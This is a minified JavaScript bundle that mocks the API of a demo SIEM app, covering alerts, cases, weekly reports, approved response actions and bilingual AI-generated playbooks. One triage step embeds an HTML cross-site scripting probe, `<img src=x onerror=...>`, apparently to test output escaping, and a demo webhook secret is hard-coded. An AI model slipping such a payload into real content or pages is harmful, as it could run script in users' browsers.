e.alerts.flatMap((e,t)=>(t*7+n*3)%5<2?[]:[{alert:e,day:(t*5+n)%7}])}async function Ol(e,t,n,r){let i=Date.now(),a=Date.parse(`${t}T00:00:00Z`)+new Date().getTimezoneOffset()*6e4,o=a+7*hl,c=Dl(e,t).filter(({day:e})=>a+e*hl<=i),l=c.map(({alert:e})=>e),u=i>=o,d=e=>!u||e%9==4,f=e=>[`false_positive`,`benign`,`true_positive`][e%3],p=e=>l.filter((t,n)=>!d(n)&&f(n)===e).length,m=_l(l),h=Co(e).toSorted((e,t)=>e.level===t.level?t.number-e.number:0),ee=Ks().filter(({status:e})=>e===`silent`),te=Co(e).filter(({state:e})=>e===`open`),re=Pc().filter(({state:e})=>e===`active`);return{at:new Date(i).toISOString(),week:t,timeZone:n,from:new Date(a).toISOString(),to:new Date(o).toISOString(),alerts:{byLevel:Tl(l),before:Tl(Dl(e,ne(t,-7)).map(({alert:e})=>e)),byDay:[0,1,2,3,4,5,6].map(e=>({day:ne(t,e),byLevel:Tl(c.filter(t=>t.day===e).map(({alert:e})=>e))})),outcome:{open:l.filter((e,t)=>d(t)).length,openSevere:l.filter(({level:e},t)=>d(t)&&qt(e)>=4).length,truePositive:p(`true_positive`),falsePositive:p(`false_positive`),benign:p(`benign`)}},cases:{opened:h.length,closed:h.length-te.length,toOpen:1560,toClose:h.length>te.length?6540:null,items:h,total:h.length},rules:await Promise.all(m.slice(0,5).flatMap(e=>{let[t]=e;if(t===void 0)return[];let{ruleId:n,ruleTitle:i,author:a,ruleUrl:o,license:c}=t;return gl(n,r).then(t=>({ruleId:n,title:s(r,{ruleId:n,title:i}),level:yl(e),alerts:e.length,hosts:new Set(e.flatMap(({host:e})=>e??[])).size,falsePositives:Math.floor(e.length/3),author:a,url:o,license:c,explained:t}))})),moreRules:Math.max(m.length-5,0),watched:{hosts:Ks().filter(({lastSeenAt:e})=>e!==null).length,events:e.events.length*7},exceptions:{items:re.slice(0,1).map(({id:e,ruleTitle:t,reason:n,createdBy:r,until:i})=>({id:e,rule:t,reason:n,createdBy:r,until:i})),added:Math.min(re.length,1),inForce:re.length},pending:i-o>=7*hl?null:{unseen:Tl(e.alerts.filter(({status:e})=>e===`new`)),openCases:te.length,casesWithoutOwner:te.filter(({owner:e})=>e===null).length,silentHosts:{items:ee.map(({name:e,lastSeenAt:t})=>({name:e,lastSeenAt:t})),total:ee.length}}}}var kl=()=>T(401,`Unauthorized`,`Sign in to continue`);function Al(e){return[v.get(`/api/cases/:id/report`,async({params:t,request:n})=>{if(!j())return kl();let r=_.safeParse(t);if(!r.success)return E(r.error);let a=i.safeParse(D(n));if(!a.success)return E(a.error);let o=await Cl(e(),r.data.id,a.data.lang);return o?y.json(o):T(404,`Not Found`,`Case not found`)}),v.get(`/api/cases/:id/evidence`,async({params:t})=>{if(!j())return kl();let n=_.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=wo(r,n.data.id);if(i===void 0)return T(404,`Not Found`,`Case not found`);let a=bl(r,i.alerts),{number:o,id:s}=i.case,c={number:o,...await Sl(a)};return L({actor:M(),action:`case.evidence`,target:s,details:c}),new y(xl(a),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="${ye(o)}"`}})}),v.get(`/api/reports/week`,async({request:t})=>{if(!j())return kl();let n=Ee.safeParse(D(t));if(!n.success)return E(n.error);let{week:r,timeZone:i,lang:a}=n.data;return y.json(await Ol(e(),r,i,a))})]}var jl=`whsec_QSBrZXkgdGhhdCBvbmx5IHRoZSBkZW1vIGhhcywgMzI=`,Ml=36e5,Nl,Pl=null,Fl=()=>Nl??=Xa();function Il(e){Nl=[...Fl().filter(({id:t})=>t!==e.id),e].toSorted((e,t)=>e.name.localeCompare(t.name))}var Ll=()=>T(401,`Unauthorized`,`Sign in to continue`),Rl=e=>T(409,`Conflict`,`The action cannot be so`,[{path:e,message:e}]),zl=(e,t)=>Fl().some(n=>n.id!==t&&n.name.toLowerCase()===e.toLowerCase()),Bl=(e,t,n)=>L({actor:M(),action:e,target:t,details:n});function Vl(e){if(!j())return Ll();let t=_.safeParse(e);return t.success?Fl().find(({id:e})=>e===t.data.id)??T(404,`Not Found`,`Action not found`):E(t.error)}async function Hl(e,{id:t,tasks:n},r){let i=[...new Map(wo(e,t)?.alerts.map(e=>[e.ruleId,e])).values()].toSorted((e,t)=>De.indexOf(t.level)-De.indexOf(e.level));return(await Promise.all(i.map(async({ruleId:e,ruleTitle:t,level:i})=>{let a=await ml(e,r);if(a===null)return[];let o=(t,r)=>r.map((r,i)=>({part:t,index:i,text:r,added:n.some(({guide:n,index:r})=>n?.ruleId===e&&n.part===t&&r===i)}));return[{ruleId:e,title:t,level:i,steps:[...o(`triage`,a.triageSteps),...o(`response`,a.responseSteps)]}]}))).flat()}var Ul=(e,t,n)=>({id:ro(),text:e,state:`open`,guide:t,index:n,addedAt:new Date().toISOString(),addedBy:M(),endedAt:null,endedBy:null,note:null});function Wl(e,t){if(t.length===0)return;e.tasks.push(...t);let n=t.slice(0,20).map(({text:e})=>e);V(e,{kind:`tasks`,count:t.length,first:n})}function Gl(e,t){let n=tt.safeParse(t),r=e.runs.find(({id:e})=>e===n.data?.runId);return r===void 0?T(404,`Not Found`,`Run not found`):r.state===`waiting`?r:U(`not-waiting`)}function Kl(e){let t=Oo(e);return[v.get(`/api/cases/:id/guides`,async({params:t,request:n})=>{if(!j())return Ll();let r=_.safeParse(t);if(!r.success)return E(r.error);let a=i.safeParse(D(n));if(!a.success)return E(a.error);let o=So(e(),r.data.id);if(o===void 0)return T(404,`Not Found`,`Case not found`);let s=await Hl(e(),o,a.data.lang);return y.json({items:s})}),v.post(`/api/cases/:id/tasks`,({params:e,request:n})=>t(e,n,{schema:le,action:`case.task`,needs:`open`},async(e,t,n)=>{if(`text`in t){Wl(e,[Ul(t.text,null,null)]);return}let r=await Hl(n,e,t.lang),i=[];for(let{ruleId:e,part:n,index:a}of t.steps){let t=r.find(t=>t.ruleId===e),o=t?.steps.find(e=>e.part===n&&e.index===a);if(t===void 0||o===void 0)return T(400,`Bad Request`,`Invalid body`,[{path:`steps`,message:`no guide of this case has this step`}]);let{title:s}=t;o.added||i.push(Ul(o.text,{ruleId:e,title:s,part:n},a))}Wl(e,i)})),v.patch(`/api/cases/:id/tasks/:taskId`,({params:e,request:n})=>t(e,n,{schema:ie,action:`case.task`,needs:`open`},(t,{state:n,note:r})=>{let i=h.safeParse(e),a=t.tasks.find(({id:e})=>e===i.data?.taskId);if(a===void 0)return T(404,`Not Found`,`Task not found`);(a.state!==n||a.note!==r)&&(a.state=n,a.note=r,a.endedAt=n===`open`?null:new Date().toISOString(),a.endedBy=n===`open`?null:M(),V(t,{kind:`task`,text:a.text,state:n,note:r}))})),v.post(`/api/cases/:id/runs`,({params:e,request:n})=>t(e,n,{schema:He,action:`action.ask`,needs:`open`},(e,{actionId:t,target:n,reason:r})=>{let i=Fl().find(({id:e,enabled:n})=>e===t&&n);if(i===void 0)return U(`action-off`);let a={kind:i.target,name:n};if(!$e(i.target,n))return T(400,`Bad Request`,`Invalid body`,[{path:`target`,message:`must be an IP address`}]);if(e.runs.some(e=>e.state===`waiting`&&e.action.id===t&&e.target.name===n))return U(`asked-already`);let{id:o,name:s,description:c,host:l,approvers:u}=i,d=Date.now(),f=ro();e.runs.unshift({id:f,action:{id:o,name:s,description:c,host:l,approvers:u},target:a,reason:r,state:`waiting`,askedAt:new Date(d).toISOString(),askedBy:M(),expiresAt:new Date(d+24*Ml).toISOString(),decidedAt:null,decidedBy:null,note:null,endedAt:null,error:null}),V(e,{kind:`asked`,run:f,action:s,target:a,reason:r})})),v.post(`/api/cases/:id/runs/:runId/approve`,({params:e,request:n})=>t(e,n,{schema:Mt,action:`action.approve`,needs:`open`},t=>{let n=Gl(t,e);if(n instanceof Response)return n;let r=Fl().find(({id:e})=>e===n.action.id);if(r===void 0||!r.enabled)return U(`action-off`);if(Date.parse(r.updatedAt)>Date.parse(n.askedAt))return U(`action-changed`);if(n.action.approvers===`other`&&n.askedBy===M())return U(`own-request`);n.state=`sending`,n.decidedAt=new Date().toISOString(),n.decidedBy=M();let{id:i,target:a}=n;V(t,{kind:`approved`,run:i,action:n.action.name,target:a}),r.lastRun={at:n.decidedAt,state:`done`}})),v.post(`/api/cases/:id/runs/:runId/reject`,({params:e,request:n})=>t(e,n,{schema:Mt,action:`action.reject`,needs:`open`},(t,{note:n})=>{let r=Gl(t,e);if(r instanceof Response)return r;bo(t,r,n)})),v.get(`/api/actions`,()=>j()?y.json({items:Fl()}):Ll()),v.post(`/api/actions`,async({request:e})=>{if(!j())return Ll();let t=Je.safeParse(await O(e));if(!t.success)return E(t.error);let{credentials:n,...r}=t.data;if(Fl().length>=30)return Rl(`too-many`);if(zl(r.name))return Rl(`name-taken`);let i=new Date().toISOString(),a={...r,id:ro(),enabled:!0,host:new URL(n.url).host,lastRun:null,createdAt:i,updatedAt:i};return Il(a),Bl(`action.create`,a.id,{name:a.name}),y.json({action:a,signingSecret:jl},{status:201})}),v.patch(`/api/actions/:id`,async({params:e,request:t})=>{let n=Vl(e);if(n instanceof Response)return n;let r=ft.safeParse(await O(t));if(!r.success)return E(r.error);let{credentials:i,...a}=r.data;if(a.name!==void 0&&zl(a.name,n.id))return Rl(`name-taken`);let o={id:n.id,name:a.name??n.name,description:a.description??n.description,target:a.target??n.target,approvers:a.approvers??n.approvers,enabled:a.enabled??n.enabled,host:i===void 0?n.host:new URL(i.url).host,lastRun:n.lastRun,createdAt:n.createdAt,updatedAt:new Date().toISOString()};return Il(o),Bl(`action.update`,o.id,{name:o.name}),y.json({action:o,signingSecret:null})}),v.delete(`/api/actions/:id`,({params:e})=>{let t=Vl(e);return t instanceof Response?t:(Nl=Fl().filter(({id:e})=>e!==t.id),Bl(`action.delete`,t.id,{name:t.name}),new y(null,{status:204}))}),v.post(`/api/actions/:id/test`,({params:e})=>{let t=Vl(e);return t instanceof Response?t:(Bl(`action.test`,t.id,{name:t.name}),y.json({ok:Pl===null,error:Pl}))})]}var ql=`<img src=x onerror="alert(1)"> Check the parent process.`,Jl={en:{summary:e=>`The rule "${e}" matched. Confirm whether the activity was expected.`,detects:e=>e,matters:`Unexpected activity of this kind often precedes privilege escalation or persistence.`,triage:[`Review the full event and the fields the rule uses.`,ql,`Look for related alerts on the same host within 15 minutes.`],response:[`Confirm with the system owner.`,`Contain the host if the activity is not explained.`],severity:e=>`Level ${e} reflects how specific the rule is.`,noFalsePositives:`Administrative activity.`},es:{summary:e=>`La regla "${e}" coincidió. Confirma si la actividad era esperada.`,detects:()=>`Eventos que coinciden con las condiciones de la regla.`,matters:`Una actividad inesperada de este tipo suele preceder a una escalada de privilegios o a persistencia.`,triage:[`Revisa el evento completo y los campos que usa la regla.`,ql,`Busca alertas relacionadas en el mismo host en 15 minutos.`],response:[`Confirma con el responsable del sistema.`,`Contén el equipo si la actividad no tiene explicación.`],severity:e=>`El nivel ${e} refleja lo específica que es la regla.`,noFalsePositives:`Actividad administrativa.`}};function Yl(e,t){if(e.origin!==`sigmahq`||e.path===`rules/sigma/linux/builtin/lnx_buffer_overflows.yml`)return null;let n=Jl[t];return{ruleId:e.id,lang:t,playbook:{summary:n.summary(e.title),whatItDetects:n.detects(e.description??e.title),whyItMatters:n.matters,triageSteps:[...n.triage],falsePositives:e.falsepositives.length>0?e.falsepositives:[n.noFalsePositives],responseSteps:[...n.response],severityRationale:n.severity(e.level)},rule:{title:e.title,author:e.author,url:e.url,license:e.license},generated:{tool:`content-pack/1`,model:`a-model`,at:`2026-10-26T02:47:30+00:00`,review:`unreviewed`,notice:`AI-generated content. Review it before relying on it.`},ruleChanged:null}}function Xl(e,t){let n=performance.now(),r=t.split(`
`),i=e===`linux_auth`?e=>/^\S+\s+\S+\s+\S+[^:]*:/.test(e):e===`sysmon`||e===`windows_event`||e===`journald`||e===`m365_audit`?e=>e.trimStart().startsWith(`{`):e===`syslog`||e===`fortigate`?e=>/^\s*[<{]/.test(e):e===`mikrotik`?e=>e.trim()!==``:e===`sysmon_linux`?e=>e.includes(`<Event>`):e=>/^\S+ \S+ \S+ \[[^\]]+\] "/.test(e),a=0,o=0,s=[];return r.forEach((t,n)=>{let r=t.replace(/\r$/,``);r.trim()!==``&&(i(r)?a+=1:(o+=1,s.length<20&&s.push({line:n+1,reason:e===`linux_auth`?`not a syslog line`:`not an access log line`})))}),{accepted:a,rejected:o,rejections:s,alertsCreated:0,alertsUpdated:0,durationMs:Math.round((performance.now()-n)*100)/100,pending:0,late:0}}function Zl(e){return[wi,...na(),...ko(e),...Al(e),...Kl(e),...Xs(),...Dc(e),...qa(e),...ll(e),...pl(e),...Hc(e),...ua(),...Ho(),...hc(),v.get(`/api/health`,()=>y.json({status:`ok`,db:`ok`,version:`0.1.0-mock`})),...Oa(),...Ls(e),v.get(`/api/alerts`,({request:t})=>{let n=p.safeParse(D(t));return n.success?y.json(ws(e(),n.data)):E(n.error)}),v.get(`/api/alerts/histogram`,({request:t})=>{let n=Nt.safeParse(D(t));return n.success?y.json(Ts(e(),n.data)):E(n.error)}),v.post(`/api/alerts/bulk`,async({request:t})=>{let n=u.safeParse(await O(t));if(!n.success)return E(n.error);let r=new Date().toISOString(),i=0;for(let t of e().alerts)n.data.ids.includes(t.id)&&(Object.assign(t,Kt(t,n.data),{updatedAt:r}),i+=1);return y.json({updated:i})}),v.get(`/api/alerts/:id`,({params:t})=>{let n=_.safeParse(t);if(!n.success)return E(n.error);let r=Es(e(),n.data.id);return r?y.json(r):T(404,`Not Found`,`No such alert.`)}),v.patch(`/api/alerts/:id`,async({params:t,request:n})=>{let r=_.safeParse(t);if(!r.success)return E(r.error);let i=we.safeParse(await O(n));if(!i.success)return E(i.error);let a=e().alerts.find(e=>e.id===r.data.id);return a?(Object.assign(a,Kt(a,i.data),{updatedAt:new Date().toISOString()}),i.data.note!==void 0&&(a.note=i.data.note),y.json(a)):T(404,`Not Found`,`No such alert.`)}),v.get(`/api/rules`,({request:t})=>{let n=xe.safeParse(D(t));return n.success?y.json(Ds(e(),n.data)):E(n.error)}),v.get(`/api/rules/:id`,({params:t})=>{let n=g.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=r.rules.find(e=>e.id===n.data.id);return i?y.json({rule:i,source:r.ruleSources.get(i.id)??``,waiting:fa(i),own:Wc(i.id)}):T(404,`Not Found`,`No such rule.`)}),v.get(`/api/rules/:id/playbook`,({params:t,request:n})=>{let r=g.safeParse(t);if(!r.success)return E(r.error);let i=be.safeParse(D(n));if(!i.success)return E(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return T(404,`Not Found`,`Rule not found`);let o=Yl(a,i.data.lang);return o?y.json(o):T(404,`Not Found`,`No playbook for this rule`)}),v.get(`/api/playbooks/in-short`,({request:t})=>{let n=re.safeParse(D(t));if(!n.success)return E(n.error);let r=n.data.rules.flatMap(t=>{let r=e().rules.find(({id:e})=>e===t),i=r&&Yl(r,n.data.lang);return i?[{ruleId:t,text:`${i.playbook.summary.split(`. `)[0]}.`}]:[]});return y.json({items:r})}),v.patch(`/api/rules/:id`,async({params:t,request:n})=>{let r=g.safeParse(t);if(!r.success)return E(r.error);let i=ce.safeParse(await O(n));if(!i.success)return E(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return T(404,`Not Found`,`No such rule.`);let{enabled:o,level:s}=i.data;if(o!==void 0&&(a.enabled=o),s!==void 0){let e=a.authorLevel??a.level;a.level=s??e,a.level===e?delete a.authorLevel:a.authorLevel=e}return y.json(a)}),v.get(`/api/stats/overview`,({request:t})=>{let n=te.safeParse(D(t));return n.success?y.json(As(e(),n.data)):E(n.error)}),v.get(`/api/attack`,({request:t})=>{let n=d.safeParse(D(t));return n.success?y.json(js(e(),n.data)):E(n.error)}),v.get(`/api/coverage`,()=>y.json(ha)),v.post(`/api/ingest/upload`,async({request:e})=>{let t=ve.safeParse(D(e));if(!t.success)return E(t.error);if(!(e.headers.get(`content-type`)??``).startsWith(`text/plain`))return T(415,`Unsupported Media Type`,`Send text/plain.`);let n=await e.text();return new TextEncoder().encode(n).length>5242880?T(413,`Payload Too Large`,`The upload limit is 5 MB.`):y.json(Xl(t.data.source,n))})]}var Ql;function $l(){return Ql??=Qr(),Ql}function eu(e){Ql=e}var tu=Zl($l);function nu(e,{intervalMs:t=45e3,seed:n=7}={}){let r=xr(n);return n=>{let i=setTimeout(()=>n.onOpen(),0),a=setInterval(()=>{let t=e(),i=x(r,t.alerts.filter(e=>e.level!==`informational`)),a=Date.now(),o=new Date(a).toISOString(),s={...i,id:Cr(a,r),status:`new`,resolution:null,note:null,count:1,firstSeen:o,lastSeen:o,matchedAt:o,createdAt:o,updatedAt:o};t.alerts.unshift(s),t.alertEvents.set(s.id,t.alertEvents.get(i.id)??[]),n.onMessage(`alert.created`,JSON.stringify(s))},t);return{close:()=>{clearTimeout(i),clearInterval(a)}}}}var ru=[[`Something is trying every page of web-02`,`Algo está probando todas las páginas de web-02`],[`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`,`Es nuestro propio escáner, que corre una vez al mes. La próxima vez habrá una excepción para su dirección.`],[`Somebody got into bastion-01 as deploy`,`Alguien entró a bastion-01 como deploy`],[`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`,`Llamé a quien usa deploy: no fue él.
La cuenta está cerrada, sus claves están cambiadas y se está copiando el disco del equipo.`],[`The same address is on web-01 now. I am looking at what it left there.`,`La misma dirección está ahora en web-01. Estoy viendo qué dejó ahí.`],[`Change the keys of deploy on every server that has them`,`Cambiar las claves de deploy en todos los servidores que las tienen`],[`It had one on six servers. All of them are new.`,`Tenía una en seis servidores. Todas son nuevas.`],[`Look for the same address in the other servers, a week back`,`Buscar la misma dirección en los otros servidores, una semana atrás`],[`It guessed the password of deploy, and hours later it came back through the web.`,`Adivinó la contraseña de deploy, y horas después volvió por la web.`],[`Block an address`,`Bloquear una dirección`],[`The firewall drops what comes from it for a day, and then lets it in again.`,`El firewall descarta lo que viene de ella por un día, y después la deja entrar otra vez.`],[`Disable a user`,`Cerrar la cuenta de un usuario`],[`Closes the account in the directory and ends its sessions. Undo it there.`,`Cierra la cuenta en el directorio y termina sus sesiones. Se deshace ahí.`],[`Security channel`,`Canal de seguridad`],[`On call`,`De guardia`],[`IT manager`,`Jefa de sistemas`],[`Asked the intern team lead to confirm.`,`Le pedí a quien está a cargo de los practicantes que lo confirme.`],[`Password typo during maintenance.`,`Contraseña mal escrita durante el mantenimiento.`],[`Internal QA test of the search template.`,`Prueba interna de calidad de la plantilla de búsqueda.`],[`Blocked 192.0.2.66 at the firewall.`,`Se bloqueó 192.0.2.66 en el firewall.`],[`Quarterly internal vulnerability scan.`,`Escaneo interno de vulnerabilidades de cada trimestre.`],[`Vulnerability scanner of the office: it runs every Monday.`,`Escáner de vulnerabilidades de la oficina: corre cada lunes.`],[`Practice of systems administration, until the term ends.`,`Prácticas de administración de sistemas, hasta que acabe el ciclo.`],[`The databases are being moved.`,`Mudanza de las bases de datos.`],[`Customers and sales`,`Clientes y ventas`],[`Systems`,`Sistemas`],[`Standby database`,`Base de datos de respaldo`],[`Comes and goes`,`Va y viene`],[`Bots that try passwords`,`Bots que prueban contraseñas`],[`Scanner`,`Escáner`],[`List of last year`,`Lista del año pasado`],[`From a forum`,`De un foro`],[`Failed sign-ins`,`Inicios de sesión fallidos`],[`Web errors without the health check`,`Errores web sin la comprobación de estado`],[`Contractor`,`Contratista`],[`Office laptop`,`Laptop de la oficina`]],iu={en:new Map(ru.map(([e,t])=>[t,e])),es:new Map(ru)};function au(e,t){return typeof t==`string`?iu[e].get(t)??t:Array.isArray(t)?t.map(t=>au(e,t)):typeof t!=`object`||!t?t:Object.fromEntries(Object.entries(t).map(([t,n])=>[t,au(e,n)]))}var ou={today:2400,before:2300},su=e=>v.get(`${Dt}/rules/:id/playbook`,async({params:t,request:n})=>{let{lang:r}=be.parse(D(n)),i=()=>T(404,`Not Found`,`No playbook for this rule`),a=$l().rules.find(({id:e})=>e===t.id);if(!a)return i();let o=await e(`/ambar-siem/playbooks/${a.id}.json`);if(!o.ok)return i();let{playbooks:s,generated:c}=await o.json(),{id:l,title:u,author:d,url:f,license:p}=a,m={ruleId:l,lang:r,playbook:s[r],rule:{title:u,author:d,url:f,license:p},generated:c,ruleChanged:null};return y.json(m)}),cu=e=>v.get(`${Dt}/playbooks/in-short`,async({request:t})=>{let{lang:n,rules:r}=re.parse(D(t)),i=await e(`/ambar-siem/playbooks/in-short.json`),a=i.ok?await i.json():{},o=r.flatMap(e=>{let t=a[e]?.[n];return t===void 0?[]:[{ruleId:e,text:t}]});return y.json({items:o})});function lu(e){let t=e.target instanceof Element?e.target.closest(`a[download]`):null;t instanceof HTMLAnchorElement&&t.pathname.startsWith(`/api/`)&&(e.preventDefault(),window.fetch(t.href).then(async e=>{let n=/filename="([^"]+)"/.exec(e.headers.get(`content-disposition`)??``)?.[1],r=e.headers.get(`content-type`)??void 0;e.ok&&Yt(n??t.download,await e.text(),r)}))}async function uu(e){if(!/^application\/json\b/.test(e.headers.get(`content-type`)??``))return e;let{lang:t}=document.documentElement,n=au(Wt(t)?t:Gt(),await e.json()),{status:r,headers:i}=e;return new Response(JSON.stringify(n),{status:r,headers:i})}function du(){eu(Qr({ordinary:ou})),hi();let e=window.fetch.bind(window),t=[su(e),cu(e),...tu];return window.fetch=async(n,r)=>{let i=new Request(n,r);if(!new URL(i.url).pathname.startsWith(`/api/`))return e(i);let a=await Ht(t,i);return a?uu(a):new Response(null,{status:404})},document.addEventListener(`click`,lu),nu($l)}export{du as startDemo};